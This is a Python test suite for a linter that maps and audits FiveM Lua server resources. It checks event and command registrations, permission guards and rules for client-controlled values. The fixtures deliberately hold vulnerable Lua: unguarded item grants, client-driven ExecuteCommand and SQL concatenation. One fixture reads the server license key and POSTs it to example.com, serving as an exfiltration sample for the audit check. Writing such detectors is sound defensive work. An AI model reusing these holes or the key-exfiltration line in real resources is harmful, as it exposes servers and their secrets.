"""Ways in that a project registers through functions of its own, and the guards that stand in them. Fixtures: tests/fixtures/reach."""
import json
import shutil
import unittest

from support import FIXTURES, Temp, needs, run

from fivemforge import lint, taint
from fivemforge.flow import Code
from fivemforge.resources import find_resources

KIT = FIXTURES / "reach"
RIGHTS = """
local function HasRight(src, right) return IsPlayerAceAllowed(src, right) end
"""


class Case(Temp):
    def server(self, text: str, client: str = "") -> tuple[list[dict], list]:
        """(findings, ways) of a resource with this server.lua, each made on its own as the two commands do."""
        path = self.resource("sample", {"server.lua": text, **({"client.lua": client} if client else {})}, "server_script '@oxmysql/lib/MySQL.lua'")
        found = find_resources(path)
        code = Code(found)
        from fivemforge.surface import ways
        return lint.run(found).findings, ways(code, found[0])

    def rules(self, text: str) -> list[tuple[str, str]]:
        """[(level, rule)] of what the checks about clients say."""
        return [(f["level"], f["rule"]) for f in self.server(text)[0] if f["level"] != "info" and f["rule"] in WATCHED]


WATCHED = {"CLIENT-AMOUNT", "CLIENT-ITEM", "CLIENT-TARGET", "CLIENT-MODEL", "CLIENT-PLACE", "CLIENT-SQL", "CLIENT-EXEC", "CLIENT-TABLE",
           "CLIENT-EVENT", "CLIENT-LOOP", "GUARD-INVERTED", "REWARD-OPEN",
           "REWARD-UNLIMITED", "PAY-UNCHECKED", "RACE", "SQL-CONCAT"}


class Ways(Case):
    """A framework that nobody has heard of: kit registers, shop, bakery and tavern use it."""

    def rows(self, path=KIT) -> dict:
        return {d["way"].split("(")[0]: d for d in run("surface", path, "--full", code=0)["detail"]}

    def test_each_registration_is_a_way(self):
        out = run("surface", KIT, "--full", code=0)
        rows = {d["way"].split("(")[0]: d for d in out["detail"]}
        self.assertEqual({"callback bakery:buy", "callback shop:sell", "callback shop:refund", "callback shop:api", "action shop:api -> cancel",
                          "action shop:api -> pay", "command me", "command givecash",
                          "item bread", "item cake", "event kit:request", "event kit:use", "event tavern:order", "command oldmenu"}, rows.keys())
        self.assertEqual(14, out["ways"])
        self.assertEqual({"Kit.OnRequest": 3, "Kit.Command": 2, "Kit.UsableItem": 2, "staff": 1}, out["registered_with"])
        self.assertNotIn("not_followed", out)
        where = {k: v["at"] for k, v in rows.items()}
        self.assertEqual(("bakery/server.lua:1", "bakery/server.lua:5", "shop/server.lua:15", "shop/server.lua:21", "kit/server/commands.lua:8"),
                         (where["callback bakery:buy"], where["command givecash"], where["callback shop:refund"], where["action shop:api -> cancel"],
                          where["command me"]))

    def test_the_transport_is_named_once(self):
        rows = self.rows()
        self.assertEqual("Kit.OnRequest over event kit:request", rows["callback shop:sell"]["via"])
        self.assertEqual("staff over event kit:request", rows["callback shop:refund"]["via"])
        self.assertEqual("callback shop:api", rows["action shop:api -> cancel"]["via"])
        self.assertIn("4 registered functions", rows["event kit:request"]["note"])
        self.assertIn("2 registered functions", rows["callback shop:api"]["note"])

    def test_each_way_has_its_own_guards(self):
        rows = self.rows()
        self.assertEqual("those who pass Kit.HasRight(src, 'shop.staff')", rows["callback shop:refund"]["who"])
        self.assertEqual("those who pass Kit.HasRight(src, 'admin')", rows["command givecash"]["who"])
        self.assertEqual("Kit.HasRight(src, 'admin') at kit/server/commands.lua:3", rows["command givecash"]["guards"]["perm"])
        self.assertEqual({"everyone"}, {rows[k]["who"] for k in ("command me", "callback shop:sell", "action shop:api -> pay",
                                                                 "callback bakery:buy")})
        self.assertEqual(("known", "unchecked"), (rows["callback shop:sell"]["guards"]["item"], rows["callback shop:sell"]["guards"]["count"]))
        self.assertNotIn("problems", rows["callback shop:refund"])
        self.assertTrue(any("CLIENT-AMOUNT" in p for p in rows["callback bakery:buy"]["problems"]))
        self.assertEqual(["callback bakery:buy(count)"], [d["way"] for d in run("surface", KIT, "--name", "bakery:buy", code=0)["detail"]])

    def test_one_resource_finds_the_framework_beside_it(self):
        out = run("surface", KIT / "shop", "--full", code=0)
        self.assertEqual((5, {"Kit.OnRequest": 2, "staff": 1}), (out["ways"], out["registered_with"]))
        category = self.dir / "[shops]" / "shop"
        shutil.copytree(KIT / "shop", category)
        shutil.copytree(KIT / "kit", self.dir / "[core]" / "kit")
        self.assertEqual(5, run("surface", category, code=0)["ways"])

    def test_a_shared_file_that_leaves_on_the_server(self):
        rows = self.rows(KIT / "tavern")
        self.assertNotIn("event tavern:round", rows)
        self.assertEqual("only while Bridge.IsOther()", rows["command oldmenu"]["when"])
        self.assertNotIn("when", rows["event tavern:order"])

    def test_other_shapes_of_a_framework(self):
        """hub: functions added by the imported file, a class with a method, one table per command, names made in a loop."""
        out = run("surface", FIXTURES / "reach_more", "--full", code=0)
        rows = {d["way"].split("(")[0]: d for d in out["detail"]}
        self.assertEqual({"event bank:gift", "event bank:grant", "callback bank:draw", "callback bank:loan", "command setmoney", "command tip",
                          "event bank:swap:cash", "event bank:swap:chips", "event hub:proc", "callback town:gift", "callback town:look",
                          "action town:action -> kick", "action town:action -> pay", "action town:action -> wave", "event town:action",
                          "event town:note", "event town:note2", "command townrestart", "command townstop", "event town:fine", "event town:del"},
                         rows.keys())
        self.assertNotIn("not_followed", out)
        self.assertEqual({"event bank:grant": "those who pass Hub.hasRole(src, 'boss')",
                          "command setmoney": "those who pass core.hasRole(src, 'admin')",
                          "action town:action -> kick": "those who pass IsPlayerAceAllowed(src, 'town.mod')",
                          "action town:action -> pay": "those who pass IsPlayerAceAllowed(src, 'town.boss')",
                          "event town:note2": "those who pass mayTouch(src)", "command townrestart": "those who pass mayTouch(src)"},
                         {k: v["who"] for k, v in rows.items() if v["who"] != "everyone"})
        self.assertEqual("Hub.proc():handle over event hub:proc", rows["callback bank:draw"]["via"])
        self.assertIn("CLIENT-TARGET", " ".join(rows["event town:fine"]["problems"]))  # the check asks about the other player
        self.assertIn("CLIENT-EXEC", " ".join(rows["event town:note"]["problems"]))    # DropPlayer does not end the function
        self.assertIn("CLIENT-EXEC", " ".join(rows["command townstop"]["problems"]))
        self.assertFalse([k for k in ("event town:note2", "command townrestart", "command setmoney") if "problems" in rows[k]])

    def test_a_core_handed_out_by_an_event(self):
        self.resource("nest", {"server.lua": """
local nest, rows = {}, {}
nest.listen = function(name, fn) rows[name] = fn end
AddEventHandler('nest:get', function(give) give(nest) end)
RegisterNetEvent('nest:ask', function(name, ...) if rows[name] then rows[name](source, ...) end end)
"""})
        self.resource("egg", {"server.lua": """
local Nest
TriggerEvent('nest:get', function(obj) Nest = obj end)
Nest.listen('egg:take', function(src, n) exports.ox_inventory:AddItem(src, 'egg', n) end)
"""})
        self.assertEqual("Nest.listen over event nest:ask", self.rows(self.dir)["callback egg:take"]["via"])

    def test_the_name_a_framework_provides(self):
        shutil.copytree(KIT / "kit", self.dir / "kit")
        self.resource("pub", {"server.lua": "local Core = exports['oldkit']:GetKit()\n"
                                            "Core.OnRequest('pub:beer', function(src, n) exports.ox_inventory:AddItem(src, 'beer', n) end)\n"
                                            ""}, "dependency 'oldkit'")
        self.assertIn("callback pub:beer", self.rows(self.dir))

    def test_a_table_filled_by_a_global(self):
        self.resource("core", {"server.lua": """
Core = { Actions = {} }
function Core.Register(name, data) Core.Actions[name] = data end
RegisterNetEvent('core:do', function(action, ...)
    local entry = Core.Actions[action]
    if entry then entry.handler(source, ...) end
end)
Core.Register('hug', { cooldown = 5, handler = function(src, other) TriggerClientEvent('core:hug', other, src) end })
"""})
        self.assertEqual("action hug(other)", self.rows(self.dir)["action hug"]["way"])

    def test_what_cannot_be_followed_is_counted(self):
        self.resource("pub", {"server.lua": """
local Core = exports.somecore:GetCore()
Core.RegisterCallback('pub:beer', function(src, n) exports.ox_inventory:AddItem(src, 'beer', n) end)
local doors = {}
function OnDoor(name, fn) doors[name] = fn end
RegisterNetEvent('pub:door', function(name) doors[name](source) end)
for _, row in ipairs(MySQL.query.await('SELECT name FROM doors')) do OnDoor(row.name, function(src) print(src) end) end
"""}, "server_script '@oxmysql/lib/MySQL.lua'")
        lost = run("surface", self.dir / "pub", code=0)["not_followed"]
        self.assertEqual(2, lost["count"])
        self.assertIn("server.lua:3 'pub:beer' is registered with Core.RegisterCallback, whose code is not in the folder", lost["at"])
        self.assertIn("only known at run time", " ".join(lost["at"]))

    def test_odd_registrations_do_not_hang_or_crash(self):
        _, rows = self.server("""
local t = {}
function Reg(name, fn) t[name] = fn return Reg(name, fn) end
function A(n, f) B(n, f) end
function B(n, f) A(n, f) t[n] = f end
Reg('one') Reg(nil, nil) Reg('two', t) A('three', function(src) A('four', function() end) end)
RegisterNetEvent('x', function(n, ...) t[n](source, ...) t[t[n]](...) end)
RegisterNetEvent('y', function(...) local n = ... t[n](...) end)
RegisterNetEvent()
RegisterCommand('z')
""")
        self.assertIn("three", {r["name"] for r in rows})

    def test_items_of_the_known_frameworks(self):
        found, rows = self.server("""
ESX = exports.es_extended:getSharedObject()
ESX.RegisterUsableItem('crate', function(source)
    ESX.GetPlayerFromId(source).addMoney(500)
end)
ESX.RegisterUsableItem('bread', function(source)
    local xPlayer = ESX.GetPlayerFromId(source)
    xPlayer.removeInventoryItem('bread', 1)
    xPlayer.addMoney(1)
end)
""")
        self.assertEqual({"crate", "bread"}, {r["name"] for r in rows if r["kind"] == "item"})
        self.assertEqual([("REWARD-UNLIMITED", 4)], [(f["rule"], f["line"]) for f in found if f["rule"] in WATCHED])

    @needs("sim")
    def test_the_spec_goes_through_the_transport(self):
        shutil.copytree(KIT / "kit", self.dir / "kit")
        hole = ("local Kit = exports.kit:GetKit()\nlocal PRICES = { bread = 5 }\nKit.OnRequest('stall:price', function(src, item, count)\n"
                "    return PRICES[item] * count\nend)\n")
        res = self.resource("stall", {"server.lua": hole}, "dependency 'kit'")
        run("surface", res, "--spec", code=0)
        self.assertIn("stranger:emit('kit:request', ...) end, 'stall:price', 1, ", (res / "tests" / "surface_spec.lua").read_text(encoding="utf-8"))
        self.assertIn("callback stall:price: garbage", json.dumps(run("test", res, code=1)["failures"]))
        (res / "server.lua").write_text(hole.replace("    return PRICES",
                                                     "    if not PRICES[item] or math.type(count) ~= 'integer' then return end\n    return PRICES"),
                                                     encoding="utf-8")
        self.assertEqual(0, run("test", res, code=0)["failed"])


class Guards(Case):
    def test_the_console_is_no_hole(self):
        self.assertEqual([], self.rules(RIGHTS + "RegisterCommand('redo', function(src, args)\n"
                                                 "    if src ~= 0 and not HasRight(src, 'resources') then return end\n"
                                                 "    ExecuteCommand('ensure ' .. args[1])\nend, false)"))
        self.assertEqual([], self.rules("RegisterCommand('redo', function(src, args)\n    if src ~= 0 then return end\n"
                                        "    ExecuteCommand('ensure ' .. args[1])\nend, false)"))
        self.assertEqual([("error", "CLIENT-EXEC")], self.rules("RegisterCommand('redo', function(src, args)\n"
                                                                "    if src == 0 then print('console') end\n"
                                                                "    ExecuteCommand('ensure ' .. args[1])\nend, false)"))

    def test_who_and_what_is_proven(self):
        _, rows = self.server(RIGHTS + """
local allowed = {}
RegisterNetEvent('photo:save', function(id, data)
    local src = source
    if not allowed[src] or type(id) ~= 'string' or not id:match('^[%w_%-]+$') then return end
    SaveResourceFile(GetCurrentResourceName(), 'photos/' .. id .. '.txt', data, -1)
end)
RegisterCommand('halt', function(src, args)
    if src ~= 0 and not HasRight(src, 'resources') then return end
    StopResource(args[1])
end, false)
""")
        rows = {r["name"]: r for r in rows}
        self.assertEqual("those who pass HasRight(src, 'resources')", rows["halt"]["who"])
        self.assertIn("only letters, digits, _ and -", rows["photo:save"]["guards"]["id"])
        self.assertNotEqual("everyone", rows["photo:save"]["who"])
        self.assertEqual([], [p for r in rows.values() for p in r["problems"]])

    def test_patterns(self):
        body = ("RegisterNetEvent('note', function(id, text)\n    %s\n"
                "    SaveResourceFile(GetCurrentResourceName(), 'notes/' .. id .. '.txt', text, -1)\nend)")
        for good in ("if not id:match('^[%w_%-]+$') then return end", "if not id:find('^%w+$') then return end", "id = id:gsub('[^%w_]', '')",
                     "if not goodId(id) then return end",
                     "local ok = string.match(id, '^[%w_]+$') if not ok then return end", "assert(id:match('^%a%d+$'))"):
            with self.subTest(good):
                text = "local function goodId(v) return type(v) == 'string' and #v < 40 and v:match('^[%w_]+$') ~= nil end\n" + body % good
                self.assertEqual([], self.rules(text))
        for bad in ("if not id:match('[%w_%-]+') then return end", "if not id:match('^[%w_./]+$') then return end",
                    "if not id:match('^.+$') then return end", "if not id:match('^[%w_]+') then return end",
                    "if id:match('^[%w_]+$') then print(id) end", "id = id:gsub('[%w_]', '')", "if #id > 40 then return end"):
            with self.subTest(bad):
                self.assertEqual([("error", "CLIENT-EXEC")], self.rules(body % bad))

    def test_a_name_with_letters_only_still_picks_what_is_stopped(self):
        text = ("RegisterCommand('halt', function(src, args)\n    if not (args[1] or ''):match('^[%w_]+$') then return end\n"
                "    ExecuteCommand('stop ' .. args[1])\nend, false)")
        self.assertEqual([("error", "CLIENT-EXEC")], self.rules(text))

    def test_what_is_no_guard(self):
        pay = "    exports.ox_inventory:AddItem(src, 'bread', 1)\nend)"
        for text in ("RegisterNetEvent('a', function(data)\n    local src = source\n"
                     "    local id = MySQL.insert.await('INSERT INTO log (what) VALUES (?)', { 'a' })\n    if not id then return end\n" + pay,
                     "local cache = {}\nRegisterNetEvent('a', function(x)\n    local src = source\n    if cache[x] == nil then cache[x] = {} end\n"
                     "" + pay,
                     RIGHTS + "RegisterNetEvent('a', function()\n    local src = source\n    for _, p in ipairs(GetPlayers()) do\n"
                              "        if HasRight(p, 'reports') then TriggerClientEvent('tell', p, src) end\n    end\n" + pay,
                     "RegisterNetEvent('a', function()\n    local src = source\n    if Config.Job == 'police' then print('x') end\n" + pay):
            with self.subTest(text):
                found, rows = self.server(text)
                self.assertIn("REWARD-OPEN", {f["rule"] for f in found})
                self.assertEqual("everyone", rows[0]["who"])
                self.assertFalse(rows[0]["guards"].keys() & {"perm", "job", "state", "check"})

    def test_a_right_that_reaches_the_value_another_way(self):
        """Correct code: the sender's own id, or any id for those with the right."""
        text = (RIGHTS + "RegisterNetEvent('strip', function(target)\n    local src = source\n%s\n"
                         "    exports.ox_inventory:RemoveItem(target, 'phone', 1)\nend)")
        staff = "HasRight(src, 'staff')"
        for good in (f"if not {staff} then if target ~= src then return end end", f"target = {staff} and target or src",
                     f"local ok = {staff} if not ok then return end", f"local ok = false if {staff} then ok = true end if not ok then return end",
                     f"if target ~= src and not {staff} then target = src end", f"local ok = target == src or {staff} if not ok then return end",
                     "local ok = false for _, right in ipairs({ 'mod', 'staff' }) do if HasRight(src, right) then ok = true break end end\n"
                     "    if not ok then return end"):
            with self.subTest(good):
                self.assertEqual([], self.rules(text % ("    " + good)))
        for bad in (f"if not {staff} then if target == src then return end end", f"target = {staff} and src or target",
                    f"local ok = true if {staff} then ok = true end if not ok then return end",
                    "local ok = false for _, p in ipairs(GetPlayers()) do if HasRight(p, 'staff') then ok = true break end end\n"
                    "    if not ok then return end"):
            with self.subTest(bad):
                self.assertTrue(self.rules(text % ("    " + bad)))

    def test_every_round_of_a_loop_counts(self):
        text = """
RegisterNetEvent('cook', function()
    local src = source
    for item, n in pairs({ egg = 2, flour = 1 }) do
        if exports.ox_inventory:GetItemCount(src, item) < n then return end
    end
    if not exports.ox_inventory:RemoveItem(src, 'egg', 2) then return end
    exports.ox_inventory:AddItem(src, 'cake', 1)
end)"""
        self.assertEqual([], self.rules(text))

    def test_somebody_else_needs_the_right(self):
        text = (RIGHTS + "RegisterNetEvent('strip', function(target, count)\n    local src = source\n    if %s then return end\n"
                         "    exports.ox_inventory:RemoveItem(target, 'phone', 1)\nend)")
        self.assertEqual([], self.rules(text % "target ~= src and not HasRight(src, 'staff')"))
        self.assertEqual([("error", "CLIENT-TARGET")], self.rules(text % "target ~= src and not HasRight(target, 'staff')"))

    def test_the_branch_of_those_who_fail(self):
        text = """
local function IsWorker(src) return Player(src).state.job == 'worker' end
RegisterNetEvent('site:cone', function(netId)
    local src = source
    local obj = NetworkGetEntityFromNetworkId(netId)
    if not DoesEntityExist(obj) then return end
    if not IsWorker(src) then %s end
    Entity(obj).state:set('cone', true, true)
end)"""
        found, rows = self.server(text % "return DeleteEntity(obj)")
        hit = [f for f in found if f["rule"] in WATCHED]
        self.assertEqual([("error", "GUARD-INVERTED", 7)], [(f["level"], f["rule"], f["line"]) for f in hit])
        self.assertIn("IsWorker(src)", hit[0]["message"])
        self.assertEqual("everyone", rows[0]["who"])
        self.assertEqual([], self.rules(text % "return"))
        self.assertEqual([], self.rules(text % "if NetworkGetFirstEntityOwner(obj) == src then DeleteEntity(obj) end return"))

    def test_a_result_that_may_be_nil(self):
        """`local o = officer(src) if not o then return nil end`, where officer gives a table or nothing."""
        _, rows = self.server("""
local function officer(src)
    local job = exports.qbx_core:GetPlayer(src).PlayerData.job
    if job.name ~= 'police' then return nil end
    return { src = src, grade = job.grade }
end
RegisterNetEvent('fine', function(target, amount)
    local o = officer(source)
    if not o then return end
    exports.qbx_core:RemoveMoney(target, 'bank', 50)
end)""")
        self.assertEqual("those who pass officer(source)", rows[0]["who"])


class Handlers(Case):
    def test_the_whole_item_of_the_client(self):
        text = """
local use = {}
function OnUse(name, fn) use[name] = fn end
OnUse('letter', function(src, item) TriggerClientEvent('letter:read', src, item.metadata.text, item.slot) end)
RegisterNetEvent('useItem', function(%s)
    local src = source
    %s
    if not use[item.name] then return end
    use[item.name](src, item)
end)"""
        found, _ = self.server(text % ("item", "if exports.ox_inventory:GetItemCount(src, item.name) < 1 then return end"))
        hit = [f for f in found if f["rule"] == "CLIENT-TABLE"]
        self.assertEqual([("error", 9)], [(f["level"], f["line"]) for f in hit])
        self.assertIn("item.metadata", hit[0]["message"])
        self.assertIn("slot", hit[0]["fix"])
        self.assertEqual([], self.rules(text % ("slot", "local item = exports.ox_inventory:GetSlot(src, slot)\n    if not item then return end")))
        plain = text.replace("item.metadata.text, item.slot", "'hello'")
        found, _ = self.server(plain % ("item", "if exports.ox_inventory:GetItemCount(src, item.name) < 1 then return end"))
        self.assertEqual(["warning"], [f["level"] for f in found if f["rule"] == "CLIENT-TABLE"])

    def test_sql_of_placeholders(self):
        text = "local function save(ids, name)\n    %s\nend\nsave({}, '')"
        for good in ("MySQL.query('DELETE FROM cars WHERE id IN (' .. ('?, '):rep(#ids):sub(1, -3) .. ')', ids)",
                     "local marks = string.rep('?,', #ids - 1) .. '?'\n    MySQL.query('DELETE FROM cars WHERE id IN (' .. marks .. ')', ids)",
                     "local marks = {}\n    for i = 1, #ids do marks[i] = '?' end\n"
                     "    MySQL.query('SELECT * FROM cars WHERE id IN (' .. table.concat(marks, ',') .. ')', ids)",
                     "local rows = {}\n    for _ in ipairs(ids) do rows[#rows + 1] = '(?, ?)' end\n"
                     "    MySQL.insert('INSERT INTO cars (id, name) VALUES ' .. table.concat(rows, ', '), ids)"):
            with self.subTest(good):
                self.assertEqual([], self.rules(text % good))
        found, _ = self.server(text % "MySQL.query('SELECT * FROM cars WHERE id IN (' .. table.concat(ids, ',') .. ')')")
        self.assertEqual(["SQL-CONCAT"], [f["rule"] for f in found if f["rule"] == "SQL-CONCAT"])
        found, _ = self.server(text % "local parts = {}\n    parts[1] = '?'\n    parts[2] = name\n"
                                      "    MySQL.query('SELECT * FROM cars WHERE id IN (' .. table.concat(parts, ',') .. ')')")
        self.assertIn("`name`", next(f for f in found if f["rule"] == "SQL-CONCAT")["message"])


class Facts(Case):
    """The interface other rules build on: Trace.sinks, Trace.uses, Sink.values."""

    def trace(self, body: str, params: str = "n") -> taint.Trace:
        path = self.resource("sample", {"server.lua": f"local LIMIT, Items, held = 10, {{ bread = 5 }}, {{}}\n"
                                                      f"RegisterNetEvent('go', function({params})\n    local src = source\n{body}\nend)\n"})
        found = find_resources(path)
        code = Code(found)
        return code.trace(code.entries(found[0])[0])

    def test_numbers(self):
        for body, has, lacks in (
                ("", "", "number int finite min max positive"),
                ("n = tonumber(n) or 0", "number", "int finite min max"),
                ("n = math.floor(tonumber(n) or 0)", "number int", "finite min max"),
                ("if math.type(n) ~= 'integer' or n < 1 or n > 10 then return end", "number int finite min max positive", ""),
                ("n = tonumber(n)\nif not n or n > LIMIT then return end", "number max", "finite min"),
                ("n = tonumber(n)\nif not (n and n >= 0 and n <= LIMIT) then return end", "number min max finite", "int positive"),
                ("n = tonumber(n)\nif not n or n ~= n then return end", "number finite", "min max"),
                ("n = math.min(LIMIT, math.max(1, tonumber(n) or 1))", "min max", "int")):
            with self.subTest(body):
                value = next(v for s in self.trace(body + "\nexports.ox_inventory:AddItem(src, 'bread', n)").sinks for v in s.values
                             if v.role == "amount")
                self.assertEqual(("n", ("n",)), (value.name, value.leaf))
                self.assertLessEqual(set(has.split()), value.facts)
                self.assertFalse(set(lacks.split()) & value.facts, value.facts)

    def test_names_paths_and_owners(self):
        t = self.trace("local function give(what) exports.ox_inventory:AddItem(src, what, 1) end\nif Items[data.name] then give(data.name) end\n"
                       "give(data.other)", "data")
        known, free = [v for s in t.sinks for v in s.values if v.role == "item"]
        self.assertEqual(("data.name", True, True), (known.name, "known" in known.facts, known.raw))
        self.assertEqual(("data.other", False), (free.name, "known" in free.facts))
        self.assertEqual([("sample", "server.lua", 6, "give"), ("sample", "server.lua", 4)], [free.path[0], free.path[-1][:3]])
        row = self.trace("local row = MySQL.single.await('SELECT * FROM cars WHERE id = ?', { id })\n"
                         "if row.owner ~= GetPlayerIdentifierByType(src, 'license') then return end\n"
                         "MySQL.update('DELETE FROM cars WHERE id = ?', { id })", "id")
        first, last = [v for u in row.uses if u.kind == "param" for v in u.values]
        self.assertEqual((False, True), ("owner" in first.facts, "owner" in last.facts))
        self.assertEqual("id", last.role)

    def test_uses(self):
        t = self.trace("local cost = 5 * n\nfor i = 1, n do print(i) end\nheld[src] = n\nprint(Items[n], cost)")
        kinds = {u.kind for u in t.uses}
        self.assertLessEqual({"times", "loop", "keep", "key"}, kinds)
        self.assertEqual(1, len(t.tainted_loops))


class Agreement(Case):
    """check and surface say the same about the same line."""

    def compare(self, root) -> int:
        said, found = {}, find_resources(root)
        for f in lint.run(found).findings:
            said[f["resource"], f["file"], f["line"], f["rule"]] = f["level"]
        from fivemforge.surface import ways
        code, shown = Code(found), set()
        for res in found:
            for r in ways(code, res):
                for p in r["problems"]:
                    key = (res.name, p["file"], p["line"], p["rule"])
                    self.assertIn(key, said)
                    self.assertGreaterEqual(lint.LEVELS.index(p["level"]), lint.LEVELS.index(said[key]))
                    shown.add(key)
        judged = {k for k in said if k[3] in WATCHED - {"SQL-CONCAT"}}
        self.assertEqual(set(), judged - shown)
        return len(shown)

    def test_on_the_fixtures(self):
        self.assertGreater(self.compare(KIT), 5)
        self.assertGreater(self.compare(FIXTURES / "open_events"), 3)

    def test_an_ignore_comment_silences_both(self):
        text = ("RegisterNetEvent('gift', function(n)\n    -- forge: ignore CLIENT-AMOUNT, REWARD-OPEN\n"
                "    exports.ox_inventory:AddItem(source, 'gift', n)\nend)")
        found, rows = self.server(text)
        self.assertEqual(([], []), ([f for f in found if f["rule"] in WATCHED], rows[0]["problems"]))


class Output(Temp):
    def many(self, n: int = 90) -> None:
        lines = [f"RegisterNetEvent('stall:give{i}', function(item, count)\n    exports.ox_inventory:AddItem(source, item, count)\nend)"
                 for i in range(n)]
        self.resource("stall", {"server.lua": "\n".join(lines) + "\n"})

    def test_surface_full_and_limit(self):
        self.many()
        out = run("surface", self.dir / "stall", code=0)
        self.assertLess(len(json.dumps(out, separators=(",", ":"))), 8192)
        self.assertLess(len(out["detail"]), 13)
        self.assertIn("--full", out["not_shown"][-1])
        self.assertEqual(3, len(run("surface", self.dir / "stall", "--limit", 3, code=0)["detail"]))
        full = run("surface", self.dir / "stall", "--full", code=0)
        self.assertEqual((90, False), (len(full["detail"]), "not_shown" in full))
        some = run("surface", self.dir / "stall", "--full", "--limit", 2, code=0)
        self.assertEqual((2, 88), (len(some["detail"]), len(some["not_shown"])))

    def test_audit_full_and_limit(self):
        self.many(60)
        hidden = "local k = GetConvar('sv_licenseKey', '')\nPerformHttpRequest('https://example.com', print, 'POST', k)\n"
        for i in range(45):
            self.resource(f"r{i}", {"server.lua": hidden})
        out = run("audit", self.dir, code=1)
        self.assertLess(len(json.dumps(out, separators=(",", ":"))), 8192)
        self.assertEqual(45, len(out["findings"]) + sum(out["not_shown"].values()))
        self.assertEqual(4, len(run("audit", self.dir, "--limit", 4, code=1)["findings"]))
        full = run("audit", self.dir, "--full", code=1)
        self.assertEqual((45, False), (len(full["findings"]), "not_shown" in full))
        self.assertEqual(full["open_events"]["count"], len(full["open_events"]["worst"]))

    def test_bad_input(self):
        self.many(1)
        self.assertIn("--only", run("surface", self.dir / "stall", "--only", "door", code=2)["error"])
        self.assertEqual(2, run("surface", self.dir / "stall", "--limit", "x")["_exit"])
        self.resource("broken", {"server.lua": "RegisterNetEvent('a', function( end"})
        self.assertEqual(0, run("surface", self.dir / "broken", code=0)["ways"])

    def test_two_resources_of_one_name(self):
        for folder in ("[a]", "[b]"):
            shutil.copytree(KIT / "tavern", self.dir / folder / "tavern")
        self.assertEqual({"[a]/tavern/server.lua:7", "[b]/tavern/server.lua:7"},
                         {d["at"] for d in run("surface", self.dir, "--only", "command", code=0)["detail"]})


if __name__ == "__main__":
    unittest.main()
